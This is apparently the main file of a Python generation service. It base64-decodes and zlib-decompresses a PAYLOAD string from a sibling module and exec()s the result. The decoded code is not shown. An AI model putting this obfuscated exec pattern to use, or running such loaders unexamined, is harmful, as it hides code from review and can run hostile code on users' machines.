# AVA generation-service main v1.9.13
from __future__ import annotations
import base64, zlib
from pathlib import Path
import importlib.util

_payload_path = Path(__file__).with_name("main_payload.py")
_spec = importlib.util.spec_from_file_location("ava_main_payload", _payload_path)
_mod = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(_mod)
_raw = zlib.decompress(base64.b64decode(_mod.PAYLOAD.encode("ascii")))
exec(compile(_raw, str(Path(__file__).resolve()), "exec"), globals())
